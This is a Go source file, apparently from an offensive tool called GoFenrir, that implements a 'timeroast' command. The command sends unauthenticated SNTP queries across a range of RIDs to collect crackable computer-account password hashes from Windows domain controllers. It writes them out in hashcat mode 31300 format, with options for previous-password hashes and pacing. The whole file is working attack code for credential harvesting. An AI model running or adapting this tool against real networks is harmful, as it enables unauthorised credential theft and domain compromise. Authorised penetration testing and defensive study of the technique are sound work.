package root

import (
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/0xbbuddha/GoFenrir/core"
	"github.com/0xbbuddha/GoFenrir/modules/sntp"
	"github.com/spf13/cobra"
)

var (
	troastRIDs   string
	troastOut    string
	troastOldPwd bool
	troastPort   int
	troastRate   int
)

var timeroastCmd = &cobra.Command{
	Use:   "timeroast [target...]",
	Short: "Timeroast: collect crackable computer-account hashes over SNTP (no creds)",
	Run:   runTimeroast,
}

// parseRIDs expands a spec like "1-5000" or "500,1000-1100,1337" into a RID
// list. Ranges are inclusive; whitespace is ignored.
func parseRIDs(spec string) ([]uint32, error) {
	var out []uint32
	for _, part := range strings.Split(spec, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if lo, hi, ok := strings.Cut(part, "-"); ok {
			a, err1 := strconv.ParseUint(strings.TrimSpace(lo), 10, 32)
			b, err2 := strconv.ParseUint(strings.TrimSpace(hi), 10, 32)
			if err1 != nil || err2 != nil || a > b {
				return nil, fmt.Errorf("invalid RID range %q", part)
			}
			for r := a; r <= b; r++ {
				out = append(out, uint32(r))
			}
		} else {
			v, err := strconv.ParseUint(part, 10, 32)
			if err != nil {
				return nil, fmt.Errorf("invalid RID %q", part)
			}
			out = append(out, uint32(v))
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no RIDs to query")
	}
	return out, nil
}

func runTimeroast(cmd *cobra.Command, args []string) {
	targets, err := resolveTargets("", args, false)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}
	rids, err := parseRIDs(troastRIDs)
	if err != nil {
		core.Failure(fmt.Sprintf("[Timeroast] %s", err.Error()))
		os.Exit(1)
	}

	var allLines []string
	for _, host := range targets {
		out := &core.OutputBuffer{}
		results, err := sntp.Roast(host, troastPort, rids, troastOldPwd,
			time.Duration(troastRate)*time.Microsecond, time.Duration(Timeout)*time.Second)
		if err != nil {
			out.Raw(core.StatusLine("SNTP", host, troastPort, "", fmt.Sprintf("%s[-]%s %s", core.ColorRed, core.ColorReset, core.FriendlyError(err))))
			out.Flush()
			continue
		}
		body := fmt.Sprintf("%s[+]%s timeroast: %d account(s) over %d RID(s)", core.ColorGreen, core.ColorReset, len(results), len(rids))
		out.Raw(core.StatusLine("SNTP", host, troastPort, "", body))
		out.Section("Timeroast hashes (hashcat -m 31300)", len(results))
		for i, r := range results {
			out.TreeEntryColored(r.Hash, core.ColorRed, i == len(results)-1)
			allLines = append(allLines, r.Hash)
		}
		out.Flush()
	}

	if troastOut != "" && len(allLines) > 0 {
		if err := os.WriteFile(troastOut, []byte(strings.Join(allLines, "\n")+"\n"), 0o600); err != nil {
			core.Failure(fmt.Sprintf("[Timeroast] write: %s", err.Error()))
		} else {
			core.Info(fmt.Sprintf("[Timeroast] wrote %d hash(es) to %s", len(allLines), troastOut))
		}
	}
}

func init() {
	timeroastCmd.Flags().StringVarP(&troastRIDs, "rids", "r", "1-5000", "RIDs to query (e.g. 1-5000 or 500,1000-1100)")
	timeroastCmd.Flags().StringVarP(&troastOut, "out", "o", "", "Write hashcat -m 31300 lines to this file")
	timeroastCmd.Flags().BoolVar(&troastOldPwd, "old-pwd", false, "Request each account's previous password hash")
	timeroastCmd.Flags().IntVar(&troastPort, "port", 123, "SNTP/NTP UDP port")
	timeroastCmd.Flags().IntVar(&troastRate, "rate", 5000, "Microseconds between queries (pacing)")
	rootCmd.AddCommand(timeroastCmd)
}
